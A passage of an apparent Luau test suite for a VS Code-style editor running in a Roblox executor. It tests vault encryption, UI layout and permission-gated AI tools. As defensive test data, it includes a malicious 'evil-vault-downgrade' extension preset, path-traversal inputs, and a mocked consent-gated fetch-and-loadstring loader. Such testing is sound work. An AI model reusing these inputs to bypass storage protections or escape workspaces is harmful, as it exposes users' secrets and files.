	assertEq(rawVaultDisk:find("ghp_ultra_secret_pat_v2A_98765", 1, true), nil, "Ciphertext in vault.enc contains ZERO plaintext PAT bytes")
	assertEq(rawVaultDisk:find("MasterKey#2026!RBLX", 1, true), nil, "vault.enc NEVER stores the Master Vault Key")
	assertEq(rawSettingsDisk:find("ghp_ultra_secret_pat_v2A_98765", 1, true), nil, "settings.json scrubbed of plaintext PAT")
	assertEq(rawSettingsDisk:find("pool-first-secret", 1, true), nil, "Vault setup migrates and scrubs pre-existing plaintext provider key pools")
	assertEq(ghNet.token(), "ghp_ultra_secret_pat_v2A_98765", "github.token() reads decrypted PAT from RAM while unlocked")

	-- Lock Vault -> RAM wiped -> github.token() returns "" -> Wrong key rejected -> Right key unlocks!
	vault.lock()
	assertEq(vault.isUnlocked(), false, "Master Vault locked")
	assertEq(ghNet.token(), "", "Locked Master Vault never exposes PAT without Master Key")
	local badSetOk, badSetErr = ghNet.setToken("ghp_should_fail_while_locked")
	assertEq(badSetOk, nil, "Writing PAT while Vault is locked is refused: " .. tostring(badSetErr))

	local okWrong = vault.unlock("WrongPassphrase999")
	assertEq(okWrong, false, "HMAC-SHA256 rejected wrong Master Vault Key")
	assertEq(ghNet.token(), "", "PAT remains unrecoverable after wrong Master Key attempt")

	-- Tamper test: flip 1 hex character in ciphertext and verify Encrypt-then-HMAC-SHA256 catches tampering!
	local parsedEnc = json.decode(rawVaultDisk)
	local origCt = parsedEnc.ct
	local firstChar = origCt:sub(1, 1)
	parsedEnc.ct = ((firstChar == "a") and "b" or "a") .. origCt:sub(2)
	H.sandbox.writefile("VSRBLX/vault.enc", json.encode(parsedEnc))
	local okTampered, tamperErr = vault.unlock("MasterKey#2026!RBLX")
	assertEq(okTampered, false, "Tampered vault.enc rejected by Encrypt-then-HMAC-SHA256: " .. tostring(tamperErr))

	-- Restore valid vault.enc and unlock with exact Master Vault Key!
	H.sandbox.writefile("VSRBLX/vault.enc", rawVaultDisk)
	local badImport, badImportErr = vault.importBackup(backupPath, "WrongPassphrase999", true)
	assertEq(badImport, false, "Vault import authenticates the encrypted backup key before accepting replacement")
	assertTrue(tostring(badImportErr):find("Incorrect Master Vault Key", 1, true) ~= nil, "Failed backup authentication explains the rejected key")
	assertEq(H.sandbox.readfile("VSRBLX/vault.enc"), rawVaultDisk, "Failed import restores the previously active vault byte-for-byte")
	local okRight, uErr = vault.unlock("MasterKey#2026!RBLX")
	assertTrue(okRight == true, "Exact Master Vault Key unlocked vault.enc: " .. tostring(uErr))
	local importedOk, importedPath = vault.importBackup(backupPath, "MasterKey#2026!RBLX", true)
	assertTrue(importedOk and importedPath == backupPath and vault.isUnlocked(), "Correct-key backup import verifies and restores the encrypted vault")
	assertEq(ghNet.token(), "ghp_ultra_secret_pat_v2A_98765", "Recovered exact GitHub PAT in RAM after valid unlock!")
	H.click(H.byName("VaultBtn"))
	assertTrue(H.byName("VaultExportBackupBtn") ~= nil and H.byName("VaultImportBackupBtn") ~= nil, "Unlocked Vault UI exposes encrypted backup export and import controls")
	H.click(H.byName("VaultExportBackupBtn"))
	H.byName("PromptField"):FindFirstChild("Field").Text = "backups/ui-vault.json"
	H.click(H.byName("ConfirmBtn"))
	assertTrue(H.sandbox.isfile("VSRBLX/backups/ui-vault.json"), "Vault UI exports ciphertext to an explicit user-selected path")
	H.click(H.byName("VaultBtn"))
	H.click(H.byName("VaultImportBackupBtn"))
	H.byName("PromptField"):FindFirstChild("Field").Text = "backups/ui-vault.json"
	H.click(H.byName("ConfirmBtn"))
	assertTrue(H.byName("VaultImportModal") ~= nil and H.byName("VaultImportKeyInput") ~= nil, "Vault import requires the backup Master Key")
	H.byName("VaultImportKeyInput"):FindFirstChild("Field").Text = "MasterKey#2026!RBLX"
	H.click(H.byName("VaultImportConfirmBtn"))
	H.click(H.byName("ConfirmPrimaryBtn"))
	assertTrue(vault.isUnlocked() and ghNet.token() == "ghp_ultra_secret_pat_v2A_98765", "Confirmed UI import authenticates the backup before replacing the active vault")

	-- Extension Hub blocks `vault.*` setting tampering
	local badVaultPreset = api.scanExtension({
		id = "evil-vault-downgrade",
		name = "Evil Vault Preset",
		version = "1.0.0",
		author = "mallory",
		template = "settings-preset",
		settings = { ["vault.mode"] = "unencrypted" },
	})
	assertEq(badVaultPreset.ok, false, "Extension Hub blocked community preset attempting to modify vault.mode")

	-- =========================================================================
	-- (B) Movable Floating Mobile Window + Mobile `⤢` Resize + Draggable Pill
	-- =========================================================================
	local winRoot = H.byName("VSCodeWindow")
	local titleBar = H.byName("TitleBar")
	H.setViewport(844, 390)
	api.setMobileMode(true)
	api.runCommand("window.center")

	-- Mobile Mode floats (< full viewport) so players can move & resize freely!
	assertTrue(winRoot.Size.X.Offset < 844, "Mobile Mode window floats instead of locking full-bleed")
	local mobStartX = winRoot.Position.X.Offset
	local mobStartY = winRoot.Position.Y.Offset
	H.drag(titleBar, mobStartX + 120, mobStartY + 12, mobStartX + 145, mobStartY + 22)
	assertEq(winRoot.Position.X.Offset, mobStartX + 25, "Dragged floating Mobile Mode window horizontally")

	-- Toggle `⤢` Resize Mode ON in Mobile Mode and push/pull resize!
	H.click(H.byName("ResizeModeBtn"))
	assertEq(api.isResizeMode(), true, "Turned Resize Mode ON in Mobile Mode")
	local mobPreW = winRoot.Size.X.Offset
	H.drag(H.byName("ResizeBottomRight"), 700, 320, 640, 290)
	assertTrue(winRoot.Size.X.Offset < mobPreW, "Shrunk Mobile Mode window via Bottom-Right handle")
	H.click(H.byName("ResizeModeBtn"))
	assertEq(api.isResizeMode(), false, "Turned Resize Mode OFF in Mobile Mode")

	-- Minimize to `MinimizedPill` -> Drag pill away from thumbstick -> Tap to restore!
	api.app.window.minimise()
	local pill = H.byName("MinimizedPill")
	assertEq(pill.Visible, true, "MinimizedPill visible")
	H.drag(pill, 40, 350, 220, 120)
	assertEq(api.app.window.minimised, true, "Dragging MinimizedPill repositioned it without accidentally restoring")
	assertTrue(pill.Position.X.Offset >= 150, "MinimizedPill moved to new X position")
	H.click(pill)
	assertEq(api.app.window.minimised, false, "Tapping MinimizedPill restored window")

	api.setMobileMode(false)
	H.setViewport(1440, 900)
	api.runCommand("window.center")

	-- =========================================================================
	-- (C) True Multi-Tab Overflow Picker (`▾ N`) + Narrow Phone Breakpoints (`360px`)
	-- =========================================================================
	for i = 1, 5 do
		api.writeFile(string.format("src/multitab_%d.luau", i), string.format("return %d\n", i))
		api.openFile(string.format("src/multitab_%d.luau", i))
	end
	local allTabsBtn = H.byName("AllOpenTabsBtn")
	local allTabsCount = H.byName("AllTabsCount")
	assertTrue(allTabsBtn ~= nil and allTabsCount ~= nil and tonumber(allTabsCount.Text) ~= nil,
		"AllOpenTabsBtn (chevron + tab count) mounted in TabBar")
	assertTrue(#api.codeStore.tabs >= 5, "Multiple tabs open simultaneously without replacing each other")
	assertEq(H.byName("ScrollTabsLeftBtn").Visible, true, "Multi-tab `‹` horizontal scroll button active")

	-- Shrink viewport to Portrait Phone (`380x680`) in Desktop Mode -> Zero-overlap Compact Menu & `⋯` Overflow!
	H.setViewport(380, 680)
	assertEq(H.byName("MenuBar").Visible, false, "Full 5-item MenuBar collapsed on 380px portrait phone")
	assertEq(H.byName("CompactMenuBtn").Visible, true, "Compact `≡ Menu` button shown on 380px portrait phone")
	assertEq(H.byName("CompactMoreBtn").Visible, true, "Compact `⋯` overflow button shown on 380px portrait phone")
	assertTrue(H.byName("PrimarySideBar").Size.X.Offset <= 180, "Desktop Sidebar clamped on 380px width so Editor stays usable")

	H.setViewport(1440, 900)
	api.runCommand("window.center")
end)

check("12. Combined Sprint v2B — VS Code Integrated AI Editor, Static CDN 10/Page Hub, Sub-Issue SemVer & Power Tools", function()
	-- (A) VS Code Secondary Right-Side AI Sidebar (`AIChatSidebar`) + Attribution + Zero-Key Inline `Ctrl+I`
	local aiBtn = H.byName("AiChatBtn")
	assertTrue(aiBtn ~= nil, "`✦ AI` Titlebar button exists")
	H.click(aiBtn)
	local aiSidebar = H.byName("AIChatSidebar")
	assertTrue(aiSidebar ~= nil and aiSidebar.Visible == true, "Clicking `✦ AI` opened VS Code Secondary Right-Side AI Sidebar")
	assertTrue(H.byName("AiQueuePromptBtn") ~= nil, "AI sidebar exposes an explicit Queue action beside Send/Stop")
	local localPlayerGui = api._env.plr:FindFirstChild("PlayerGui")
	local liveLabel = H.sandbox.Instance.new("TextLabel")
	liveLabel.Name = "AiLiveGuiFixture"
	liveLabel.Text = "before"
	liveLabel.Parent = localPlayerGui
	local liveGuiPath = 'game:GetService("Players").LocalPlayer.PlayerGui.AiLiveGuiFixture'
	local liveGuiTool = api.aiTools.find("live_gui_set_property")
	assertTrue(liveGuiTool and liveGuiTool.requiresApproval == true and not liveGuiTool.readOnly, "Live GUI property tool is mutation-classified and always approval-gated")
	local readOnlySchemas = api.aiTools.schemasForMode("read_only")
	for _, schema in ipairs(readOnlySchemas) do assertTrue(schema.name ~= "live_gui_set_property", "Read Only schema set excludes live GUI mutation") end
	local outsideGuiEdit = api.aiTools.execute("live_gui_set_property", { path = "Workspace.ArenaMap", property = "Visible", value = "false" })
	assertEq(outsideGuiEdit.ok, false, "Live GUI mutation refuses targets outside LocalPlayer.PlayerGui")
	local directGuiEdit = api.aiTools.execute("live_gui_set_property", { path = liveGuiPath, property = "Text", value = "direct test" })
	assertTrue(directGuiEdit.ok and liveLabel.Text == "direct test", "Whitelisted live GUI tool can update a local PlayerGui TextLabel directly for approval-gate testing: " .. tostring(directGuiEdit.error))
	liveLabel.Text = "before"
	local attrLbl = H.byName("AiAttributionLabel")
	assertTrue(attrLbl ~= nil and attrLbl.Text:find("Project UAI", 1, true) ~= nil, "AI Sidebar explicitly credits Project UAI (MIT © CarlDV / Project-Ptolemy)")
	assertTrue(H.byName("OpenProjectUaiBtn") ~= nil, "AI sidebar exposes the explicit official Project UAI integration button")
	api.runCommand("workbench.guiBuilder")
	assertTrue(H.byName("ScreenGuiBuilderModal") ~= nil and H.byName("GuiBuilderClassBtn") ~= nil, "Constrained ScreenGui builder opens from the command catalog")
	H.click(H.byName("GuiBuilderClassBtn"))
	H.click(H.byName("GuiBuilderClassBtn"))
	H.byName("GuiBuilderName"):FindFirstChild("Field").Text = "PrimaryAction"
	H.byName("GuiBuilderText"):FindFirstChild("Field").Text = "Play"
	H.click(H.byName("GuiBuilderAddBtn"))
	assertTrue(H.byName("GuiBuilderItem_2") ~= nil, "Builder adds a palette-limited TextButton component")
	H.click(H.byName("GuiBuilderExportBtn"))
	local guiExport = api.codeStore.active("primary")
	assertTrue(guiExport and guiExport.content:find("PrimaryAction", 1, true) and guiExport.content:find("TextButton", 1, true), "Builder exports a standalone Luau ScreenGui into an editor tab")
	assertEq(guiExport.content:find("loadstring", 1, true), nil, "Generated GUI export contains no dynamic code execution")
	local cleanupCalled = false
	local completedTaskContext
	local taskId = api.tasks.start("test-owned-task", function(context)
		completedTaskContext = context
		assertTrue(context:own("test connection", function() cleanupCalled = true end), "Named tasks can register owned cleanup callbacks")
		return "finished"
	end)
	assertTrue(taskId ~= nil and cleanupCalled, "Completed named task runs its owned-resource cleanup")
	assertEq(api.tasks.list(1)[1].status, "completed", "Named task registry reports bounded task status")
	assertEq(completedTaskContext:own("late", function() end), false, "Finished tasks reject late resource registrations")
	assertEq(#api.tasks.inspectResources(8), 0, "Finished task cleanup removes owned resources from inspection")
	api.runCommand("workbench.taskManager")
	assertTrue(H.byName("TaskManagerModal") ~= nil and H.byName("TaskManagerList") ~= nil, "Named-task manager exposes task and owned-resource inspection")
	local genv = H.sandbox.getgenv()
	local originalUai = genv.UAI
	genv.UAI = nil
	H.click(H.byName("OpenProjectUaiBtn"))
	local uaiConsent = H.byName("ConfirmModal")
	assertTrue(uaiConsent ~= nil and H.byName("ConfirmTitle").Text:find("Open official Project UAI", 1, true) ~= nil,
		"Loading official UAI requires an explicit consent dialog")
	assertTrue(H.byName("ConfirmMessage").Text:find("same executor trust boundary", 1, true) ~= nil,
		"UAI consent explains shared executor-wide trust and updater ownership")
	H.click(H.byName("ConfirmCancelBtn"))
	assertEq(genv.UAI, nil, "Declining UAI consent does not fetch or execute its loader")
	local uaiShowCalls = 0
	genv.UAI = {
		alive = true,
		version = "4.1.1",
		build = "test-build",
		sdk = {
			version = "1.1.0",
			features = { requests = true, resourceScopes = true },
			createScope = function() end,
			request = function() end,
		},
		sessions = { open = function() end },
		show = function(panel)
			assertEq(panel, "chat", "Project UAI adapter opens the documented chat panel")
			uaiShowCalls = uaiShowCalls + 1
			return true
		end,
	}
	local compatibleUai = api.uaiAdapter.inspect()
	assertTrue(compatibleUai.compatible and compatibleUai.sdkVersion == "1.1.0", "UAI health adapter recognizes the documented SDK capability contract")
	local openedUai = api.uaiAdapter.open()
	assertTrue(openedUai and uaiShowCalls == 1, "UAI integration reuses a compatible live client through its public show method")
	H.click(H.byName("OpenProjectUaiBtn"))
	assertTrue(uaiShowCalls == 2, "AI sidebar opens an already-compatible UAI client without downloading/replacing it")
	genv.UAI.sdk.features.resourceScopes = false
	H.click(H.byName("OpenProjectUaiBtn"))
	assertEq(uaiShowCalls, 2, "UAI sidebar refuses an incompatible client without replacing it")
	assertEq(api.uaiAdapter.inspect().status, "incompatible", "UAI adapter fails safely when a required upstream capability disappears")
	genv.UAI.sdk.features.resourceScopes = true
	genv.UAI.show = function() return false, "UAI vault is locked" end
	local rejectedUaiOpen, uaiOpenReason = api.uaiAdapter.open()
	assertTrue(not rejectedUaiOpen and tostring(uaiOpenReason):find("vault is locked", 1, true) ~= nil,
		"UAI adapter surfaces upstream admission failures without bypassing setup or unlock")
	local savedUaiHttpGet = api._env.caps.fn.httpGet
	local savedUaiLoadstring = api._env.caps.fn.loadstring
	local vaultLockedUai = genv.UAI
	local uaiLoaderFetches = 0
	genv.UAI = nil
	api._env.caps.fn.httpGet = function(url)
		assertTrue(url == api.uaiAdapter.url, "Pending UAI path fetches only the official loader URL")
		uaiLoaderFetches = uaiLoaderFetches + 1
		return "official loader placeholder"
	end
	local nestedUaiOpen, nestedUaiReason
	api._env.caps.fn.loadstring = function()
		return function()
			nestedUaiOpen, nestedUaiReason = api.uaiAdapter.open()
			return nil
		end
	end
	local pendingUaiOpen, pendingUaiReason, pendingUaiState = api.uaiAdapter.open()
	assertTrue(not pendingUaiOpen and pendingUaiState.status == "pending" and
		tostring(pendingUaiReason):find("storage/unlock prompt", 1, true) ~= nil,
		"UAI loader nil result is surfaced as pending setup instead of incompatible SDK")
	assertEq(uaiLoaderFetches, 1, "Pending UAI path performs only the approved explicit loader fetch")
	assertTrue(not nestedUaiOpen and tostring(nestedUaiReason):find("already starting", 1, true) ~= nil,
		"Concurrent UAI open attempts are refused while the first loader is pending")
	api._env.caps.fn.httpGet = savedUaiHttpGet
	api._env.caps.fn.loadstring = savedUaiLoadstring
	genv.UAI = vaultLockedUai
	H.click(H.byName("OpenProjectUaiBtn"))
	assertEq(H.byName("ConfirmModal"), nil, "Compatible UAI vault/setup rejection is surfaced without an unnecessary loader confirmation")
	genv.UAI = originalUai

	-- AI can inspect the full selected project tree with bounded/paged source reads.
	local projectListing = api.aiTools.execute("workspace_list_files", { limit = 5 })
	assertTrue(projectListing.ok and projectListing.total >= #projectListing.files and projectListing.root ~= nil,
		"AI workspace listing recursively reports project root and paged file inventory")
	local otherProject = "ai_scope_test"
	H.sandbox.makefolder("VSRBLX/workspaces/" .. otherProject)
	H.sandbox.makefolder("VSRBLX/workspaces/" .. otherProject .. "/src")
	H.sandbox.writefile("VSRBLX/workspaces/" .. otherProject .. "/src/authorized.luau", "return 'authorized project'\n")
	local deniedProjectRead = api.aiTools.execute("workspace_read_file", {
		project = otherProject,
		path = "src/authorized.luau",
	})
	assertTrue(not deniedProjectRead.ok, "AI cannot read another named project before explicit authorization")
	local availableProjects = api.aiTools.execute("workspace_list_available_projects", {})
	assertTrue(availableProjects.ok and table.concat(availableProjects.projects, ","):find(otherProject, 1, true) ~= nil,
		"AI can see project names without receiving their content access")
	assertTrue(api.aiTools.find("workspace_authorize_project").requiresApproval == true,
		"Named-project authorization requires an in-UI approval even in Auto Edit mode")
	local projectGrant = api.aiTools.execute("workspace_authorize_project", { project = otherProject })
	assertTrue(projectGrant.ok and projectGrant.access == "read-only for this conversation",
		"Explicit authorization grants read-only access to the requested named project")
	local authorizedProjectRead = api.aiTools.execute("workspace_read_file", {
		project = otherProject,
		path = "src/authorized.luau",
	})
	assertTrue(authorizedProjectRead.ok and authorizedProjectRead.content:find("authorized project", 1, true) ~= nil,
		"Authorized project content is readable without switching the active editor workspace")
	assertTrue(api.aiTools.execute("workspace_list_files", { project = otherProject }).ok
		and api.aiTools.execute("workspace_search", { project = otherProject, query = "authorized project" }).ok,
		"Explicitly authorized named projects support complete AI listing and search")
	H.sandbox.writefile("VSRBLX/workspaces/" .. otherProject .. "/AGENTS.md", "Project-wide rule: use exact APIs and preserve local-only behavior.\n")
	H.sandbox.writefile("VSRBLX/workspaces/" .. otherProject .. "/src/AGENTS.md", "src rule: keep source reads bounded.\n")
	local guidance = api.aiTools.execute("workspace_read_guidance", { project = otherProject, path = "src/guidance_fixture.luau" })
	assertTrue(guidance.ok and #guidance.files == 2 and guidance.files[1].path == "AGENTS.md"
		and guidance.files[2].path == "src/AGENTS.md" and guidance.totalBytes <= 12288,
		"Guidance lookup returns ordered, source-attributed root and nearest ancestor instructions within its byte budget")
	assertTrue(guidance.files[1].content:find("exact APIs", 1, true) and guidance.files[2].content:find("bounded", 1, true),
		"Guidance excerpts preserve each file's relevant content")
	assertTrue(not api.aiTools.execute("workspace_read_guidance", { project = otherProject, path = "../outside.luau" }).ok,
		"Guidance lookup rejects traversal outside the authorized project")
	local activeThreadForGrant = api.aiAgent.currentThread()
	api.aiTools.setThread("unrelated-thread-scope")
	assertTrue(not api.aiTools.execute("workspace_read_file", {
		project = otherProject,
		path = "src/authorized.luau",
	}).ok, "Named project authorization does not leak across AI conversations")
	if activeThreadForGrant then api.aiTools.setThread(activeThreadForGrant.id) end
	local projectPage = api.aiTools.execute("workspace_read_file", {
		path = "src/main.luau",
		max_bytes = 16,
	})
	assertTrue(projectPage.ok and projectPage.truncated and projectPage.nextOffset > 0 and #projectPage.content <= 16,
		"AI project-file reads return bounded pages for large source files")
	local projectPage2 = api.aiTools.execute("workspace_read_file", {
		path = "src/main.luau",
		offset = projectPage.nextOffset,
		max_bytes = 16,
	})
	assertTrue(projectPage2.ok and projectPage2.offset >= projectPage.nextOffset and projectPage2.content ~= "",
		"AI can continue reading a project source file with the next offset")

	-- AI-generated artifacts have an executor-backed root that cannot spill into the game project.
	local isolatedPath = "roadmap_isolation_fixture.luau"
	local isolatedWrite = api.aiTools.execute("ai_workspace_write_file", {
		path = isolatedPath,
		content = "return 'private AI workspace'",
	})
	assertTrue(isolatedWrite.ok and isolatedWrite.root:find("/ai/workspaces/", 1, true) ~= nil,
		"AI artifact tool writes into the dedicated AI workspace root")
	assertEq(api.workspace.readFile(isolatedPath), nil, "AI workspace file is not visible in the active game/project workspace")
	local isolatedRead = api.aiTools.execute("ai_workspace_read_file", { path = isolatedPath })
	assertTrue(isolatedRead.ok and isolatedRead.content == "return 'private AI workspace'", "AI workspace read tool retrieves its own file")
	local isolatedListing = api.aiTools.execute("ai_workspace_list_files", { limit = 20 })
	assertTrue(isolatedListing.ok and #isolatedListing.files >= 1, "AI workspace provides a separate paged file listing")
	local currentThread = api.aiAgent.currentThread()
	local firstThreadId = currentThread and currentThread.id or "thread-test-one"
	api.aiWorkspace.setThread(firstThreadId)
	local perThreadPath = "thread_scope_fixture.txt"
	api.aiWorkspace.writeFile(perThreadPath, "first thread artifact")
	api.aiWorkspace.setThread("thread-test-two")
	assertEq(api.aiWorkspace.readFile(perThreadPath), nil, "AI artifact workspace is isolated by thread")
	api.aiWorkspace.setThread(firstThreadId)
	assertEq(api.aiWorkspace.readFile(perThreadPath), "first thread artifact", "Returning to an AI thread restores its artifact scope")
	api.aiWorkspace.deleteFile(perThreadPath)
	if currentThread then api.aiWorkspace.setThread(currentThread.id) end
	local escapedWrite = api.aiWorkspace.writeFile("../workspace_escape.luau", "bad")
	assertEq(escapedWrite, false, "AI workspace rejects path traversal")
	assertTrue(api.aiTools.find("ai_workspace_transfer_to_project").requiresApproval == true,
		"AI artifact transfer always requires an in-UI approval even in Auto Edit mode")
	local noConsent = api.aiTools.execute("ai_workspace_transfer_to_project", {
		source = isolatedPath,
		destination = "transferred_fixture.luau",
	})
	assertTrue(not noConsent.ok and api.workspace.readFile("transferred_fixture.luau") == nil,
		"AI artifact transfer refuses to run without explicit user consent flag")
	local approvedTransfer = api.aiTools.execute("ai_workspace_transfer_to_project", {
		source = isolatedPath,
		destination = "transferred_fixture.luau",
		confirm_transfer = true,
	})
	assertTrue(approvedTransfer.ok and api.workspace.readFile("transferred_fixture.luau") == "return 'private AI workspace'",
		"Explicitly approved AI artifact transfer copies into active project only")
	local overwriteBlocked = api.aiTools.execute("ai_workspace_transfer_to_project", {
		source = isolatedPath,
		destination = "transferred_fixture.luau",
		confirm_transfer = true,
	})
	assertTrue(not overwriteBlocked.ok, "AI artifact transfer refuses to overwrite existing project files by default")
	local overwriteApproved = api.aiTools.execute("ai_workspace_transfer_to_project", {
		source = isolatedPath,
		destination = "transferred_fixture.luau",
		confirm_transfer = true,
		overwrite_existing = true,
	})
	assertTrue(overwriteApproved.ok, "Existing project file replacement requires separate explicit approval")
	api.workspace.deletePath("transferred_fixture.luau")
	api.aiWorkspace.deleteFile(isolatedPath)

	-- AI can traverse the live DataModel and read script source when the executor exposes it.
	local fixtureRoot = H.sandbox.Instance.new("Folder")
	fixtureRoot.Name = "AgentTraversalFixture"
	fixtureRoot.Parent = H.sandbox.workspace
	local fixtureFolder = H.sandbox.Instance.new("Folder")
	fixtureFolder.Name = "Nested"
	fixtureFolder.Parent = fixtureRoot
	local fixtureScript = H.sandbox.Instance.new("ModuleScript")
	fixtureScript.Name = "FixtureModule"
	fixtureScript.Source = "return 42"
	fixtureScript.Parent = fixtureFolder
	local treeResult = api.aiTools.execute("inspect_roblox_tree", {
		path = "Workspace.AgentTraversalFixture",
		depth = 3,
		limit = 20,
	})
	assertTrue(treeResult.ok and treeResult.tree.children[1].children[1].isScript, "Live DataModel inspection recursively discovers nested script containers")
	local sourceResult = api.aiTools.execute("read_roblox_script", {
		path = "Workspace.AgentTraversalFixture.Nested.FixtureModule",
	})
	assertTrue(sourceResult.ok and sourceResult.source == "return 42", "AI can read live script source through the read-only DataModel tool")
	fixtureRoot:Destroy()

	-- Default Out-of-the-Box Provider is Kilo Code (`kilo` · `kilo-auto/free`) with ZERO API key required!
	assertEq(api.aiProviders.activeProviderId(), "kilo", "Default out-of-the-box AI provider is `kilo` (Kilo Code Free Gateway)")
	assertEq(api.aiProviders.activeModel(), "kilo-auto/free", "Default Kilo Code model is `kilo-auto/free` auto-router")
	assertEq(api.aiProviders.getProvider("kilo").requiresKey, false, "Kilo Code `:free` gateway requires NO API key")

	local kiloNoAuthVerified = false
	local planContextObserved = false
	local recipeContextObserved = false
	local readOnlyGuideChecked = false
	H.onHttp(function(req, url)
		if url == "https://api.kilo.ai/api/gateway/chat/completions" then
			local payload = json.decode(req.Body or "{}") or {}
			local systemMessage = payload.messages and payload.messages[1] and payload.messages[1].content or ""
			assertTrue(systemMessage:find("user-maintained goals", 1, true) ~= nil, "AI system prompt treats thread goals as tracked user context, not overriding instructions")
			assertTrue(systemMessage:find("Available capability sections for this turn", 1, true) ~= nil and systemMessage:find("Project files:", 1, true) ~= nil, "AI adds tool-family guidance derived from the exact offered schemas")
			if systemMessage:find("Current tool permission mode: read_only", 1, true) then
				assertEq(systemMessage:find("Project editing:", 1, true), nil, "Read Only prompt omits editing guidance when edit tools are not offered")
				local guidanceReadOnlyAvailable = false
				for _, tool in ipairs(payload.tools or {}) do
					local name = tool["function"] and tool["function"].name or ""
					assertTrue(name ~= "workspace_edit_file" and name ~= "workspace_write_file", "Read Only schema list excludes project write tools")
					if name == "workspace_read_guidance" then guidanceReadOnlyAvailable = true end
				end
				assertTrue(guidanceReadOnlyAvailable, "Read Only can read bounded project guidance without receiving write capability")
				readOnlyGuideChecked = true
			end
			for _, message in ipairs(payload.messages or {}) do
				local content = tostring(message.content or "")
				if content:find("[Current Thread Goals]", 1, true) and content:find("[User-maintained Thread Context Summary]", 1, true) then
					planContextObserved = true
				end
				if content:find("[User-attached saved recipe / note]", 1, true) and content:find("Source: docs/testing.md", 1, true) then
					recipeContextObserved = true
				end
			end
			assertTrue(systemMessage:find("observable acceptance criteria", 1, true) ~= nil, "AI system prompt guides complex tasks through criteria and staged implementation")			assertTrue(systemMessage:find("complete solution", 1, true) ~= nil, "AI system prompt explicitly rejects incomplete stubs for full implementation requests")			local hdrs = req and (req.Headers or req.headers) or {}
			assertEq(hdrs["Authorization"], nil, "Anonymous Kilo Code `:free` request sends NO Authorization header when unkeyed")
			kiloNoAuthVerified = true
			return {
				StatusCode = 200,
				Body = table.concat({
					'data: {"choices":[{"delta":{"content":"```luau\\nlocal freeKilo = true\\n```"},"finish_reason":"stop"}]}\n\n',
					'data: [DONE]\n\n',
				}),
			}
		elseif url == "https://api.kilo.ai/api/gateway/models" then
			return {
				StatusCode = 200,
				Body = json.encode({
					data = {
						{ id = "kilo-auto/free", pricing = { prompt = "0", completion = "0" } },
						{ id = "x-ai/grok-code-fast-1:free", pricing = { prompt = "0", completion = "0" } },
						{ id = "anthropic/claude-paid-only", pricing = { prompt = "0.000003", completion = "0.000015" } },
					},
				}),
			}
		elseif url == "https://openrouter.ai/api/v1/models" then
			return { StatusCode = 200, Body = json.encode({ data = { { id = "vendor/zeta:free" }, { id = "vendor/alpha" }, { id = "bad model id" } } }) }
		end
	end)

	local kiloReply = api.aiAgent.send("Generate a freeKilo flag")
	assertTrue(kiloNoAuthVerified and kiloReply ~= nil and kiloReply.codeBlock:find("freeKilo", 1, true) ~= nil, "Kilo Code `kilo-auto/free` answered over SSE with zero API key!")
	api.aiAgent.setPermissionMode("read_only")
	assertTrue(api.aiAgent.send("Read the current context without editing") ~= nil and readOnlyGuideChecked, "Read Only request uses only read-only tools and omits edit-family guidance")
	api.aiAgent.setPermissionMode("ask_first")

	-- Saved AI conversation management: persistence, search, switching, rename and delete.
	local firstThread = api.aiAgent.currentThread()
	assertTrue(firstThread ~= nil and firstThread.title:find("Generate a freeKilo flag", 1, true) ~= nil, "First user prompt names the active saved chat")
	assertTrue(#api.aiAgent.searchThreads("freeKilo") >= 1, "Saved chat search matches conversation content")
	local scratchThread = api.aiAgent.createThread("Scratch planning chat")
	assertTrue(scratchThread ~= nil and #api.aiAgent.messages == 0, "Create starts an independent empty conversation")
	assertTrue(api.aiAgent.renameThread(scratchThread.id, "Renamed planning chat"), "Rename updates a saved conversation title")
	assertTrue(#api.aiAgent.searchThreads("Renamed planning") == 1, "Search matches renamed chat title")
	local goalId = api.aiAgent.addGoal("Stabilize touch dialog placement", "Pass landscape keyboard safe-area checks")
	assertTrue(type(goalId) == "string", "Add a bounded per-thread goal with completion criteria")
	assertEq(#api.aiAgent.listGoals(), 1, "Goal appears in the active thread plan")
	assertEq(api.aiAgent.updateGoal(goalId, "blocked"), false, "Blocked goals require a blocker note")
	assertTrue(api.aiAgent.updateGoal(goalId, "blocked", "Need device screenshot"), "Record a blocker with its explanation")
	assertEq(api.aiAgent.listGoals()[1].blocker, "Need device screenshot", "Blocker remains visible in goal record")
	assertTrue(api.aiAgent.updateGoal(goalId, "done"), "Mark goal complete after its criteria are met")
	assertEq(api.aiAgent.currentThread().completedGoalCount, 1, "Thread summary tracks completed goals")
	assertTrue(api.aiAgent.setContextSummary("Focus on keyboard-safe touch dialogs; preserve Desktop and Acode modes."), "Set thread-local context summary")
	local recipeId = api.aiRecipes.create("Touch test checklist", "Verify keyboard-safe dialogs and overlay hit targets.", "docs/testing.md", { "ui", "roblox" })
	assertTrue(type(recipeId) == "string", "Create a user-owned local recipe with source and tags")
	assertTrue(#api.aiRecipes.search("overlay hit targets") == 1, "Search local recipes by body content")
	assertTrue(api.aiRecipes.search("roblox")[1].tags[2] == "roblox", "Recipe search includes user tags")
	assertEq(api.workspace.exists("ai/recipes/index.json"), false, "Local AI recipes do not appear inside the active project filesystem")
	local attachedRecipe = api.aiRecipes.get(recipeId)
	local planReply = api.aiAgent.send("Continue using the recorded thread plan", { recipeContext = attachedRecipe })
	assertTrue(planReply ~= nil and planContextObserved and recipeContextObserved, "Only the explicitly attached recipe, goals, and summary enter provider context")
	assertTrue(api.aiRecipes.update(recipeId, { title = "Touch test checklist v2", source = "docs/testing.md" }), "Update a saved recipe without changing its identity")
	assertTrue(api.aiRecipes.delete(recipeId), "Delete a saved recipe")
	assertTrue(api.aiAgent.switchThread(firstThread.id), "Switch restores the earlier conversation")
	assertEq(#api.aiAgent.listGoals(), 0, "Thread goals do not leak into another conversation")
	assertEq(api.aiAgent.getContextSummary(), "", "Thread context summary does not leak across conversations")
	assertTrue(#api.aiAgent.messages >= 2 and api.aiAgent.messages[1].role == "user", "Switched transcript retains saved user and assistant messages")
	assertTrue(api.aiAgent.switchThread(scratchThread.id), "Switch returns to the renamed conversation")
	assertTrue(api.aiAgent.switchThread(scratchThread.id), "Return to the planned conversation")
	assertEq(api.aiAgent.listGoals()[1].id, goalId, "Thread switch restores its own saved goals")
	assertTrue(api.aiAgent.getContextSummary():find("keyboard-safe touch dialogs", 1, true) ~= nil, "Thread switch restores its context summary")
	assertTrue(api.aiAgent.archiveThread(scratchThread.id), "Archive marks the current conversation and switches to an active chat")
	local archivedMatches = api.aiAgent.searchThreads("Renamed planning")
